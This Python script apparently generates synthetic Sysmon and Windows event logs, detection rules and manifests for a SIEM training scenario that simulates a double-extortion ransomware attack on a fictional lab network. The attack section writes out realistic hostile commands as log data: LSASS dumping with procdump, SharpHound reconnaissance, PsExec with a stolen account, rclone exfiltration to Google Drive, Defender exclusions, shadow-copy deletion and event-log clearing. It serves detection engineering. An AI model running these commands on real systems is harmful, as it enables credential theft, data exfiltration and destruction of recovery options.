#!/usr/bin/env python3
"""Compiles Use Case 27 (RANSOMWARE_DOUBLE_EXTORTION_CHAIN) in Cymbal Labs.

A full double extortion ransomware chain on Windows: a renamed remote access
tool on an engineer workstation, LSASS dumping and domain mapping, PsExec to
the research file server, archive and Rclone data theft, Defender and recovery
removal, then encryption with a generic, unnamed encryptor. 2026 Risk 8, with
Risk 3 as a secondary fit.

Logs are NXLog JSON over syslog for WINDOWS_SYSMON and WINEVTLOG, the same shape
the other Windows use cases replay. The file server and backup server are
defined here because the registry holds no Cymbal Labs servers. Benign
look-alikes sit below the thresholds of the custom rules.
"""

from datetime import datetime, timedelta, timezone
import hashlib
import json
import os
import random

PROTO_DIR = "."
USE_CASE = "RANSOMWARE_DOUBLE_EXTORTION_CHAIN"
DOMAIN, NETBIOS = "ot.labs.cymbalgroup.com", "CYMLABS"
FS = {"hostname": "CYM-LAB-FS01", "fqdn": f"cym-lab-fs01.{DOMAIN}", "ip": "10.130.20.10", "role": "Research and batch record file server"}
BKP = {"hostname": "CYM-LAB-BKP01", "fqdn": f"cym-lab-bkp01.{DOMAIN}", "ip": "10.130.20.12", "role": "Backup and patch management server"}
SVC_ADMIN = {"name": "svc-lab-backup", "sid": "S-1-5-21-3104829101-1940281102-884120501-2201"}
SVC_PATCH = {"name": "svc-lab-patch", "sid": "S-1-5-21-3104829101-1940281102-884120501-2202"}
SYSTEM = {"name": "SYSTEM", "sid": "S-1-5-18", "domain": "NT AUTHORITY"}
VICTIMS = {1: "sasha.h", 2: "taylor.k"}
OT_USERS = ["nur.d", "quinn.e", "raha.f", "rosario.g", "sasha.h", "tal.j", "taylor.k", "tristan.l"]
# Countries are what your-gcp-project-id geo enrichment returned for each address on 2026-11-16.
RELAY_IP = {1: "185.175.208.12", 2: "185.220.101.64"}
CLOUD_IP = "142.250.190.46"
SHARES = ["Bioreactor\\Batch_Records", "Bioreactor\\Recipes", "Clinical\\Trial_CL-0417", "Clinical\\Trial_CL-0522", "Genomics\\Sequencing_Runs", "Genomics\\Variant_Calls", "QA\\Deviations", "Regulatory\\Submissions"]
EXTS = ["xlsx", "pdf", "docx", "csv", "vcf", "bam", "xml"]


def det_hex(seed, n): return hashlib.sha256(seed.encode()).hexdigest()[:n]
def guid(seed):
    h = det_hex(seed, 32)
    return "{" + f"{h[0:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:32]}" + "}"


class Cycle:
    def __init__(self, reg, idx, t0):
        self.reg, self.idx, self.t0 = reg, idx, t0
        self.name = f"cycle_{idx:02d}"
        self.salt = hashlib.sha256(f"{USE_CASE}:{self.name}".encode()).hexdigest()[:6].upper()
        self.rng = random.Random(f"{USE_CASE}:{self.name}")
        self.users, self.ws = reg["users"], reg["workstations"]
        self.victim = self.users[VICTIMS[idx]]
        self.vws = self.ws[self.victim["primary_workstation"]]
        self.ev = {"WINDOWS_SYSMON": [], "WINEVTLOG": []}
        self.rec = 400000
        self.pid = 3000
        self.lock_ext = "x" + self.salt[:4].lower()
        self.note = f"RESTORE_FILES_{self.salt}.txt"
        self.encryptor = f"C:\\ProgramData\\{self.salt.lower()}.exe"
        self.rmm = f"C:\\Users\\{self.victim['ad_samaccountname']}\\Downloads\\Vendor_Support_Session_{self.salt}.exe"
        self.relay = RELAY_IP[idx]

    def at(self, minutes, seconds=0): return self.t0 + timedelta(minutes=minutes, seconds=seconds, milliseconds=self.rng.randrange(0, 999))
    def acct(self, u): return {"name": u["ad_samaccountname"], "sid": u["ad_sid"]}
    def newpid(self):
        self.pid += self.rng.randrange(3, 40)
        return self.pid

    # ------------------------------------------------------------------ envelope
    def emit(self, lt, dt, host, source, tag, pid, eid, channel, provider, acct, category, fields, message, event_type="INFO", module="in_sysmon"):
        self.rec += 1
        ep = int(dt.timestamp())
        o = {"EventTime": ep, "Hostname": host, "Keywords": -9223372036854775808 if lt == "WINDOWS_SYSMON" else -9214364837600034816, "EventType": event_type, "SeverityValue": 2, "Severity": "INFO", "EventID": eid,
             "SourceName": source, "ProviderGuid": provider, "Version": 5 if eid == 1 else 2, "Task": eid if lt == "WINDOWS_SYSMON" else 0, "OpcodeValue": 0, "RecordNumber": self.rec, "ProcessID": pid, "ThreadID": 4000 + self.rec % 900, "Channel": channel}
        if acct:
            o.update({"Domain": acct.get("domain", NETBIOS), "AccountName": acct["name"], "UserID": acct["sid"], "AccountType": "User"})
        o["Message"] = message
        o["Category"] = category
        o["Opcode"] = "Info"
        o.update(fields)
        o.update({"EventReceivedTime": ep + 1, "SourceModuleName": module, "SourceModuleType": "im_msvistalog"})
        line = f"<14>{dt.strftime('%b')} {dt.day:2d} {dt.strftime('%H:%M:%S')} {host} {tag}[{pid}]: " + json.dumps(o, separators=(",", ":"))
        self.ev[lt].append((dt, line))

    def sysmon(self, dt, host, eid, category, title, fields, acct=SYSTEM):
        utc = dt.strftime("%Y-%m-%d %H:%M:%S.") + f"{dt.microsecond // 1000:03d}"
        f = {"RuleName": "-", "UtcTime": utc}
        f.update(fields)
        msg = title + ":\r\n" + "\r\n".join(f"{k}: {v}" for k, v in f.items())
        self.emit("WINDOWS_SYSMON", dt, host, "Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon", 3228, eid, "Microsoft-Windows-Sysmon/Operational", "{5770385F-C22A-43E0-BF4C-06F5698FFBD9}", acct, category, f, msg)

    def proc(self, dt, host, acct, image, cmd, parent_image, parent_cmd, integrity="High", cwd="C:\\Windows\\system32\\"):
        user = f"{acct.get('domain', NETBIOS)}\\{acct['name']}"
        pid = self.newpid()
        self.sysmon(dt, host, 1, "Process Create (rule: ProcessCreate)", "Process Create", {
            "ProcessGuid": guid(f"{self.salt}:{host}:{pid}"), "ProcessId": str(pid), "Image": image, "FileVersion": "-", "Description": "-", "Product": "-", "Company": "-", "OriginalFileName": image.split("\\")[-1],
            "CommandLine": cmd, "CurrentDirectory": cwd, "User": user, "LogonGuid": guid(f"logon:{host}:{acct['name']}"), "LogonId": "0x3e7" if acct["name"] == "SYSTEM" else "0x" + det_hex(host + acct["name"], 6),
            "TerminalSessionId": "0" if integrity == "System" else "1", "IntegrityLevel": integrity, "Hashes": "SHA256=" + det_hex("sha256:" + image.lower(), 64).upper(),
            "ParentProcessGuid": guid(f"{self.salt}:{host}:parent:{parent_image}"), "ParentProcessId": str(1000 + int(det_hex(parent_image + host, 3), 16)), "ParentImage": parent_image, "ParentCommandLine": parent_cmd, "ParentUser": user}, acct)
        return pid

    def fcreate(self, dt, host, image, path, acct=SYSTEM):
        utc = dt.strftime("%Y-%m-%d %H:%M:%S.") + f"{dt.microsecond // 1000:03d}"
        self.sysmon(dt, host, 11, "File created (rule: FileCreate)", "File created", {"ProcessGuid": guid(f"{self.salt}:{host}:img:{image}"), "ProcessId": str(1000 + int(det_hex(image + host, 3), 16)), "Image": image, "TargetFilename": path, "CreationUtcTime": utc, "User": f"{acct.get('domain', NETBIOS)}\\{acct['name']}"}, acct)

    def fdelete(self, dt, host, image, path, acct=SYSTEM):
        self.sysmon(dt, host, 23, "File Delete archived (rule: FileDelete)", "File Delete archived", {"ProcessGuid": guid(f"{self.salt}:{host}:img:{image}"), "ProcessId": str(1000 + int(det_hex(image + host, 3), 16)), "User": f"{acct.get('domain', NETBIOS)}\\{acct['name']}", "Image": image, "TargetFilename": path,
                    "Hashes": "SHA256=" + det_hex("sha256:" + path.lower(), 64).upper(), "IsExecutable": "false", "Archived": "true"}, acct)

    def regset(self, dt, host, image, target, details, acct=SYSTEM):
        self.sysmon(dt, host, 13, "Registry value set (rule: RegistryEvent)", "Registry value set", {"EventType": "SetValue", "ProcessGuid": guid(f"{self.salt}:{host}:img:{image}"), "ProcessId": str(1000 + int(det_hex(image + host, 3), 16)), "Image": image, "TargetObject": target, "Details": details, "User": f"{acct.get('domain', NETBIOS)}\\{acct['name']}"}, acct)

    def netconn(self, dt, host, src_ip, image, dst_ip, dport, acct=SYSTEM, dst_host=""):
        self.sysmon(dt, host, 3, "Network connection detected (rule: NetworkConnect)", "Network connection detected", {"ProcessGuid": guid(f"{self.salt}:{host}:img:{image}"), "ProcessId": str(1000 + int(det_hex(image + host, 3), 16)), "Image": image, "User": f"{acct.get('domain', NETBIOS)}\\{acct['name']}", "Protocol": "tcp", "Initiated": "true",
                    "SourceIsIpv6": "false", "SourceIp": src_ip, "SourceHostname": host, "SourcePort": str(self.rng.randrange(49200, 65000)), "SourcePortName": "-", "DestinationIsIpv6": "false", "DestinationIp": dst_ip, "DestinationHostname": dst_host, "DestinationPort": str(dport), "DestinationPortName": "https" if dport == 443 else "-"}, acct)

    def procaccess(self, dt, host, src_image, tgt_image, access, acct=SYSTEM):
        self.sysmon(dt, host, 10, "Process accessed (rule: ProcessAccess)", "Process accessed", {"SourceProcessGUID": guid(f"{self.salt}:{host}:img:{src_image}"), "SourceProcessId": str(1000 + int(det_hex(src_image + host, 3), 16)), "SourceThreadId": "6824", "SourceImage": src_image,
                    "TargetProcessGUID": guid(f"{host}:lsass"), "TargetProcessId": "712", "TargetImage": tgt_image, "GrantedAccess": access, "CallTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+9f9a4|C:\\Windows\\System32\\KERNELBASE.dll+44a7e|C:\\Windows\\SYSTEM32\\dbgcore.DLL+6b1a",
                    "SourceUser": f"{acct.get('domain', NETBIOS)}\\{acct['name']}", "TargetUser": "NT AUTHORITY\\SYSTEM"}, acct)

    def logon(self, dt, host, acct, src_host, src_ip, ltype="3"):
        msg = (f"An account was successfully logged on.\r\n\r\nNew Logon:\r\n\tSecurity ID:\t\t{acct['sid']}\r\n\tAccount Name:\t\t{acct['name']}\r\n\tAccount Domain:\t\t{NETBIOS}\r\n\tLogon ID:\t\t0x4A0FF0\r\n\r\nNetwork Information:\r\n\tWorkstation Name:\t{src_host}\r\n\tSource Network Address:\t{src_ip}\r\n\tSource Port:\t\t50088")
        self.emit("WINEVTLOG", dt, host, "Microsoft-Windows-Security-Auditing", "Microsoft-Windows-Security-Auditing", 580, 4624, "Security", "{54849625-5478-4994-A5BA-3E3B0328C30D}", None, "Logon",
                  {"SubjectUserSid": "S-1-0-0", "SubjectUserName": "-", "SubjectDomainName": "-", "SubjectLogonId": "0x0", "TargetUserSid": acct["sid"], "TargetUserName": acct["name"], "TargetDomainName": NETBIOS, "TargetLogonId": "0x" + det_hex(host + acct["name"] + str(self.rec), 6),
                   "LogonType": ltype, "LogonProcessName": "NtLmSsp " if ltype == "3" else "User32 ", "AuthenticationPackageName": "NTLM" if ltype == "3" else "Negotiate", "WorkstationName": src_host, "IpAddress": src_ip, "IpPort": str(self.rng.randrange(49200, 65000))}, msg, event_type="AUDIT_SUCCESS", module="in_default_channels")

    def service_install(self, dt, host, acct, name, image_path):
        self.emit("WINEVTLOG", dt, host, "Service Control Manager", "Service_Control_Manager", 604, 7045, "System", "{555908D1-A6D7-4695-8E1E-26931D2012F4}", acct, "-",
                  {"ServiceName": name, "ImagePath": image_path, "ServiceType": "user mode service", "StartType": "demand start", "AccountName": "LocalSystem"} if False else {"ServiceName": name, "ImagePath": image_path, "ServiceType": "user mode service", "StartType": "demand start"},
                  f"A service was installed in the system.\r\n\r\nService Name:  {name}\r\nService File Name:  {image_path}\r\nService Type:  user mode service\r\nService Start Type:  demand start\r\nService Account:  LocalSystem", module="in_default_channels")

    def log_cleared(self, dt, host, acct, channel):
        if channel == "Security":
            self.emit("WINEVTLOG", dt, host, "Microsoft-Windows-Eventlog", "Microsoft-Windows-Eventlog", 1180, 1102, "Security", "{FC65DDD8-D6EF-4962-83D5-6E5CFE9CE148}", None, "Log clear",
                      {"SubjectUserSid": acct["sid"], "SubjectUserName": acct["name"], "SubjectDomainName": NETBIOS, "SubjectLogonId": "0x4a0ff0"}, f"The audit log was cleared.\r\nSubject:\r\n\tSecurity ID:\t{acct['sid']}\r\n\tAccount Name:\t{acct['name']}\r\n\tDomain Name:\t{NETBIOS}\r\n\tLogon ID:\t0x4A0FF0", event_type="AUDIT_SUCCESS", module="in_default_channels")
        else:
            self.emit("WINEVTLOG", dt, host, "Microsoft-Windows-Eventlog", "Microsoft-Windows-Eventlog", 1180, 104, "System", "{FC65DDD8-D6EF-4962-83D5-6E5CFE9CE148}", acct, "Log clear",
                      {"SubjectUserName": acct["name"], "SubjectDomainName": NETBIOS, "Channel_cleared": channel, "BackupPath": ""}, f"The {channel} log file was cleared.", module="in_default_channels")

    # ------------------------------------------------------------------ story
    def baseline(self):
        r, U = self.rng, self.users
        apps = [("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --profile-directory=Default"),
                ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"\\\\cym-lab-fs01\\Research\\Bioreactor\\Batch_Records\\Batch_402_Yield.xlsx\""),
                ("C:\\Program Files\\Rockwell Software\\Studio 5000\\Logix Designer\\ENU\\v35\\Bin\\LogixDesigner.exe", "\"LogixDesigner.exe\" \"\\\\cym-lab-fs01\\Research\\Bioreactor\\Recipes\\BR402_v12.ACD\""),
                ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\""),
                ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile -File C:\\Scripts\\Export-BatchReport.ps1")]
        for uid in OT_USERS:
            u = U[uid]
            w = self.ws[u["primary_workstation"]]
            a = self.acct(u)
            for _ in range(6):
                image, cmd = r.choice(apps)
                self.proc(self.at(r.randrange(-70, 75), r.randrange(0, 60)), w["fqdn"], a, image, cmd, "C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE", integrity="Medium", cwd=f"C:\\Users\\{a['name']}\\")
            for _ in range(3):
                self.netconn(self.at(r.randrange(-70, 75), r.randrange(0, 60)), w["fqdn"], w["ip"], "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", r.choice(["142.250.190.46", "13.107.136.10", "52.96.165.18"]), 443, a)
            for _ in range(2):
                self.logon(self.at(r.randrange(-70, 75), r.randrange(0, 60)), FS["fqdn"], a, w["hostname"], w["ip"])
            # ordinary document saves on the file server share
            for _ in range(6):
                share, ext = r.choice(SHARES), r.choice(EXTS[:4])
                self.fcreate(self.at(r.randrange(-70, 75), r.randrange(0, 60)), FS["fqdn"], "System", f"D:\\Research\\{share}\\{r.choice(['Report', 'Summary', 'Batch', 'Protocol', 'Dataset'])}_{r.randrange(100, 999)}.{ext}", a)
        for host in (FS, BKP):
            for k in range(6):
                self.proc(self.at(-65 + k * 22, r.randrange(0, 60)), host["fqdn"], SYSTEM, "C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule", "C:\\Windows\\System32\\services.exe", "C:\\Windows\\system32\\services.exe", integrity="System")

    def lookalikes(self):
        r, U = self.rng, self.users
        # 1. IT installs the sanctioned remote support client from the software share.
        u = U["quinn.e"]
        w = self.ws[u["primary_workstation"]]
        self.proc(self.at(-52), w["fqdn"], SYSTEM, "\\\\cym-lab-fs01\\Software\\BeyondTrust\\bomgar-scc-win64.msi", "msiexec.exe /i \"\\\\cym-lab-fs01\\Software\\BeyondTrust\\bomgar-scc-win64.msi\" /qn KEY_INFO=cymbal-labs", "C:\\Windows\\System32\\msiexec.exe", "C:\\Windows\\system32\\msiexec.exe /V", integrity="System")
        self.service_install(self.at(-51), w["fqdn"], SYSTEM, "BeyondTrust Remote Support Jump Client", "\"C:\\Program Files\\Bomgar\\JumpClient\\bomgar-jpt.exe\" -service")
        # 2. The backup job lists shadow copies and prunes only the oldest one.
        for k in range(2):
            self.proc(self.at(-40 + k * 60), BKP["fqdn"], SVC_ADMIN, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe list shadows /for=D:", "C:\\Program Files\\Veeam\\Backup and Replication\\Backup\\Veeam.Backup.Manager.exe", "\"Veeam.Backup.Manager.exe\" startbackupjob", integrity="System")
            self.proc(self.at(-39 + k * 60), BKP["fqdn"], SVC_ADMIN, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /for=D: /oldest /quiet", "C:\\Program Files\\Veeam\\Backup and Replication\\Backup\\Veeam.Backup.Manager.exe", "\"Veeam.Backup.Manager.exe\" startbackupjob", integrity="System")
        # 3. Patch deployment with PsExec from the tools folder on the backup server.
        self.proc(self.at(-30), BKP["fqdn"], SVC_PATCH, "C:\\Tools\\Sysinternals\\PsExec64.exe", "C:\\Tools\\Sysinternals\\PsExec64.exe \\\\cym-lab-fs01.ot.labs.cymbalgroup.com -s msiexec.exe /i \\\\cym-lab-fs01\\Software\\Patches\\KB5044284.msi /qn", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Scripts\\Deploy-Patch.ps1")
        self.service_install(self.at(-30, 5), FS["fqdn"], SVC_PATCH, "PSEXESVC", "%SystemRoot%\\PSEXESVC.exe")
        self.logon(self.at(-30, 4), FS["fqdn"], SVC_PATCH, BKP["hostname"], BKP["ip"])
        # 4. An engineer archives a data set and uploads it to the approved bucket.
        e = U["raha.f"]
        ew, ea = self.ws[e["primary_workstation"]], self.acct(e)
        self.proc(self.at(-18), ew["fqdn"], ea, "C:\\Program Files\\7-Zip\\7z.exe", f"\"C:\\Program Files\\7-Zip\\7z.exe\" a C:\\Users\\{ea['name']}\\Documents\\BR402_validation_pack.7z \\\\cym-lab-fs01\\Research\\QA\\Deviations", "C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE", integrity="Medium")
        self.fcreate(self.at(-17), ew["fqdn"], "C:\\Program Files\\7-Zip\\7z.exe", f"C:\\Users\\{ea['name']}\\Documents\\BR402_validation_pack.7z", ea)
        self.proc(self.at(-16), ew["fqdn"], ea, "C:\\Program Files (x86)\\Google\\Cloud SDK\\google-cloud-sdk\\bin\\gcloud.cmd", f"gcloud storage cp C:\\Users\\{ea['name']}\\Documents\\BR402_validation_pack.7z gs://cymbal-labs-research-archive/validation/", "C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\System32\\cmd.exe", integrity="Medium")
        self.netconn(self.at(-16, 20), ew["fqdn"], ew["ip"], "C:\\Program Files (x86)\\Google\\Cloud SDK\\google-cloud-sdk\\platform\\bundledpython\\python.exe", CLOUD_IP, 443, ea, "storage.googleapis.com")

    def attack(self):
        r = self.rng
        v, w, va = self.victim, self.vws, self.acct(self.victim)
        H, name = w["fqdn"], va["name"]
        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        cmdexe = "C:\\Windows\\System32\\cmd.exe"
        # Stage 1: renamed remote access tool from the Downloads folder.
        self.fcreate(self.at(0), H, "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", self.rmm, va)
        self.proc(self.at(1), H, va, self.rmm, f"\"{self.rmm}\" --install \"C:\\ProgramData\\RemoteSupport\" --start-with-win --silent", "C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE", cwd=f"C:\\Users\\{name}\\Downloads\\")
        self.fcreate(self.at(1, 20), H, self.rmm, f"C:\\Users\\{name}\\Documents\\AnyDesk.exe", va)
        self.service_install(self.at(1, 30), H, va, "AnyDesk Service", "\"C:\\ProgramData\\RemoteSupport\\AnyDesk.exe\" --service")
        for k in range(4):
            self.netconn(self.at(2, k * 40), H, w["ip"], "C:\\ProgramData\\RemoteSupport\\AnyDesk.exe", self.relay, 443)
        # Stage 2: credential theft and domain mapping.
        self.proc(self.at(6), H, va, "C:\\Windows\\System32\\tasklist.exe", "tasklist  /fi \"imagename eq lsass.exe\"", cmdexe, "C:\\Windows\\system32\\cmd.exe /c tasklist /fi \"imagename eq lsass.exe\" | find \"lsass\"")
        self.fcreate(self.at(6, 30), H, "C:\\ProgramData\\RemoteSupport\\AnyDesk.exe", "C:\\ProgramData\\procdump64.exe", va)
        self.proc(self.at(7), H, va, "C:\\ProgramData\\procdump64.exe", "C:\\ProgramData\\procdump64.exe -accepteula -ma 712 C:\\ProgramData\\lsass.dmp", cmdexe, "C:\\Windows\\system32\\cmd.exe")
        self.procaccess(self.at(7, 2), H, "C:\\ProgramData\\procdump64.exe", "C:\\Windows\\system32\\lsass.exe", "0x1fffff", va)
        self.fcreate(self.at(7, 5), H, "C:\\ProgramData\\procdump64.exe", "C:\\ProgramData\\lsass.dmp", va)
        self.proc(self.at(9), H, va, "C:\\Windows\\System32\\nltest.exe", f"nltest.exe /dclist:{DOMAIN}", cmdexe, "C:\\Windows\\system32\\cmd.exe")
        self.proc(self.at(9, 30), H, va, "C:\\ProgramData\\AdFind.exe", "C:\\ProgramData\\AdFind.exe -f \"(objectcategory=computer)\" -csv name operatingSystem", cmdexe, "C:\\Windows\\system32\\cmd.exe")
        self.proc(self.at(10), H, va, "C:\\ProgramData\\SharpHound.exe", f"C:\\ProgramData\\SharpHound.exe --CollectionMethods All --Domain {DOMAIN} --OutputDirectory C:\\ProgramData", cmdexe, "C:\\Windows\\system32\\cmd.exe")
        stamp = self.at(10).strftime("%Y%m%d%H%M%S")
        for k, kind in enumerate(["users", "groups", "computers", "domains", "gpos", "ous"]):
            self.fcreate(self.at(11, k * 3), H, "C:\\ProgramData\\SharpHound.exe", f"C:\\ProgramData\\{stamp}_{kind}.json", va)
        # Stage 3: PsExec to the file server and the backup server with the stolen service account.
        self.fcreate(self.at(14), H, "C:\\ProgramData\\RemoteSupport\\AnyDesk.exe", "C:\\PsExec64.exe", va)
        for k, srv in enumerate((FS, BKP)):
            self.proc(self.at(15 + k * 2), H, va, "C:\\PsExec64.exe", f"PsExec64 \\\\{srv['hostname']} -accepteula -u {NETBIOS}\\{SVC_ADMIN['name']} -p ******** -s cmd", cmdexe, "C:\\Windows\\system32\\cmd.exe", cwd="C:\\")
            self.logon(self.at(15 + k * 2, 3), srv["fqdn"], SVC_ADMIN, w["hostname"], w["ip"])
            self.service_install(self.at(15 + k * 2, 4), srv["fqdn"], SVC_ADMIN, "PSEXESVC", "%SystemRoot%\\PSEXESVC.exe")
            self.proc(self.at(15 + k * 2, 6), srv["fqdn"], SYSTEM, cmdexe, "\"cmd\"", "C:\\Windows\\PSEXESVC.exe", "C:\\Windows\\PSEXESVC.exe", integrity="System")
        F = FS["fqdn"]
        # Stage 4: archive and exfiltrate research data with a renamed Rclone.
        self.proc(self.at(20), F, SYSTEM, "C:\\Program Files\\7-Zip\\7z.exe", f"\"C:\\Program Files\\7-Zip\\7z.exe\" a -p{self.salt} -mhe=on C:\\ProgramData\\rd_{self.salt.lower()}.7z D:\\Research\\Clinical D:\\Research\\Genomics", cmdexe, "\"cmd\"", integrity="System")
        self.fcreate(self.at(22), F, "C:\\Program Files\\7-Zip\\7z.exe", f"C:\\ProgramData\\rd_{self.salt.lower()}.7z")
        rclone = "C:\\ProgramData\\svcupdate.exe"
        self.fcreate(self.at(22, 30), F, "C:\\Windows\\PSEXESVC.exe", rclone)
        self.fcreate(self.at(22, 40), F, "C:\\Windows\\PSEXESVC.exe", "C:\\ProgramData\\r.conf")
        self.proc(self.at(23), F, SYSTEM, rclone, f"C:\\ProgramData\\svcupdate.exe --config C:\\ProgramData\\r.conf --max-size 4G --transfers=16 --no-check-certificate copy C:\\ProgramData\\rd_{self.salt.lower()}.7z gdrive:/cymlabs-{self.salt.lower()} --drive-chunk-size 64M", "C:\\Windows\\PSEXESVC.exe", "C:\\Windows\\PSEXESVC.exe", integrity="System")
        for k in range(6):
            self.netconn(self.at(23, 10 + k * 25), F, FS["ip"], rclone, CLOUD_IP, 443, SYSTEM, "www.googleapis.com")
        # Stage 5: remove defences and recovery options on both servers.
        for k, srv in enumerate((FS, BKP)):
            S, base = srv["fqdn"], 28 + k * 3
            self.proc(self.at(base), S, SYSTEM, ps, "powershell.exe -ep bypass -c \"Add-MpPreference -ExclusionPath C:\\ProgramData -ExclusionExtension .exe\"", cmdexe, "\"cmd\"", integrity="System")
            self.regset(self.at(base, 10), S, ps, "HKLM\\Software\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableOnAccessProtection", "DWORD (0x00000001)")
            self.proc(self.at(base, 20), S, SYSTEM, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", cmdexe, "\"cmd\"", integrity="System")
            self.proc(self.at(base, 30), S, SYSTEM, "C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic shadowcopy delete", cmdexe, "\"cmd\"", integrity="System")
            self.proc(self.at(base, 40), S, SYSTEM, ps, "powershell.exe -c \"Get-WmiObject Win32_Shadowcopy | Remove-WmiObject\"", cmdexe, "\"cmd\"", integrity="System")
            self.proc(self.at(base, 50), S, SYSTEM, cmdexe, "cmd.exe /c \"echo delete shadows all | diskshadow.exe\"", cmdexe, "\"cmd\"", integrity="System")
            self.proc(self.at(base, 60), S, SYSTEM, "C:\\Windows\\System32\\bcdedit.exe", "bcdedit.exe /set {default} recoveryenabled No", cmdexe, "C:\\Windows\\system32\\cmd.exe /c bcdedit.exe /set {default} recoveryenabled No", integrity="System")
            self.proc(self.at(base, 70), S, SYSTEM, "C:\\Windows\\System32\\wbadmin.exe", "wbadmin delete catalog -quiet", cmdexe, "\"cmd\"", integrity="System")
            self.proc(self.at(base, 80), S, SYSTEM, "C:\\Windows\\System32\\wevtutil.exe", "wevtutil.exe cl Security", cmdexe, "\"cmd\"", integrity="System")
            self.log_cleared(self.at(base, 82), S, SVC_ADMIN, "Security")
            self.log_cleared(self.at(base, 84), S, SVC_ADMIN, "System")
        # Stage 6: encryption on the file server.
        self.fcreate(self.at(35), F, "C:\\Windows\\PSEXESVC.exe", self.encryptor)
        self.proc(self.at(36), F, SYSTEM, self.encryptor, f"{self.encryptor} -path D:\\Research -ext .{self.lock_ext} -threads 8 -note {self.note}", cmdexe, "\"cmd\"", integrity="System")
        self.encrypted = 0
        k = 0
        for share in SHARES:
            self.fcreate(self.at(36, 5 + k // 2), F, self.encryptor, f"D:\\Research\\{share}\\{self.note}")
            for n in range(20):
                ext = EXTS[(n + len(share)) % len(EXTS)]
                base = f"D:\\Research\\{share}\\{share.split(chr(92))[-1]}_{1000 + n * 7}.{ext}"
                self.fcreate(self.at(36, 6 + k // 2), F, self.encryptor, base + "." + self.lock_ext)
                if n % 3 == 0:
                    self.fdelete(self.at(36, 6 + k // 2), F, self.encryptor, base)
                self.encrypted += 1
                k += 1
        self.fcreate(self.at(38), F, self.encryptor, f"C:\\Users\\Public\\Desktop\\{self.note}")

    # ------------------------------------------------------------------ output
    def write(self):
        out_dir = os.path.join(PROTO_DIR, "dist", "use_cases", USE_CASE, self.name)
        ev_dir, ent_dir, rules_dir = (os.path.join(out_dir, d) for d in ("EVENTS", "ENTITIES", "rules"))
        for d in (ev_dir, ent_dir, rules_dir): os.makedirs(d, exist_ok=True)
        counts = {}
        for lt, items in self.ev.items():
            items.sort(key=lambda x: x[0])
            with open(os.path.join(ev_dir, f"{lt}.log"), "w", encoding="utf-8") as f:
                f.write("\n".join(line for _, line in items) + "\n")
            counts[lt] = len(items)
        import compile_use_case_oauth_supply_chain as ctx
        bu_cfg = self.reg["business_units"]["cymbal-labs"]
        ad_lines = []
        for uid in OT_USERS:
            u = self.users[uid]
            ad_lines.append(json.dumps(ctx.build_ad_user_record(u, self.users, bu_cfg), separators=(",", ":")))
            ad_lines.append(json.dumps(ctx.build_ad_computer_record(self.ws[u["primary_workstation"]], "-".join(u["ad_sid"].split("-")[:-1]), bu_cfg), separators=(",", ":")))
        with open(os.path.join(ent_dir, "WINDOWS_AD.log"), "w", encoding="utf-8") as f:
            f.write("\n".join(ad_lines) + "\n")
        counts["WINDOWS_AD"] = len(ad_lines)
        rules = build_yaral_rules()
        for rname, rtext in rules.items():
            with open(os.path.join(rules_dir, rname), "w", encoding="utf-8") as f:
                f.write(rtext)
        v = self.victim
        manifest = {"use_case": USE_CASE, "cycle": self.name, "salt": self.salt, "business_unit": "cymbal-labs", "soar_environment": "Cymbal Labs", "siem_namespace": "cymbal-labs",
                    "scenario_start_utc": self.t0.strftime("%Y-%m-%dT%H:%M:%SZ"), "patient_zero": {"uid": v["uid"], "workstation": self.vws["hostname"], "ip": self.vws["ip"]},
                    "file_server": FS, "backup_server": BKP, "stolen_service_account": SVC_ADMIN["name"], "remote_access_tool_path": self.rmm, "relay_ip": self.relay,
                    "encryptor_path": self.encryptor, "encrypted_extension": "." + self.lock_ext, "ransom_note": self.note, "encrypted_file_count": self.encrypted,
                    "benign_lookalikes": ["sanctioned remote support client installed from the software share", "backup job pruning the oldest shadow copy", "patch deployment with PsExec from the tools folder", "engineer archiving a data set and uploading to the approved bucket"],
                    "counts": dict(counts, rules=len(rules))}
        with open(os.path.join(out_dir, "cycle_manifest.json"), "w", encoding="utf-8") as f:
            json.dump(manifest, f, indent=2)
        return manifest


def build_yaral_rules() -> dict[str, str]:
    path = os.path.join(PROTO_DIR, "ransomware_chain_rules.py")
    if not os.path.exists(path):
        return {}
    ns = {}
    exec(open(path, encoding="utf-8").read(), ns)
    return ns["RULES"]


def compile_cycle(reg, idx, t0):
    c = Cycle(reg, idx, t0)
    c.baseline()
    c.lookalikes()
    c.attack()
    return c.write()


def main() -> None:
    with open(os.path.join(PROTO_DIR, "cymbal_registry_v1_prototype.json"), "r", encoding="utf-8") as f:
        reg = json.load(f)
    m1 = compile_cycle(reg, 1, datetime(2026, 11, 12, 15, 0, 0, tzinfo=timezone.utc))
    m2 = compile_cycle(reg, 2, datetime(2026, 11, 18, 15, 0, 0, tzinfo=timezone.utc))
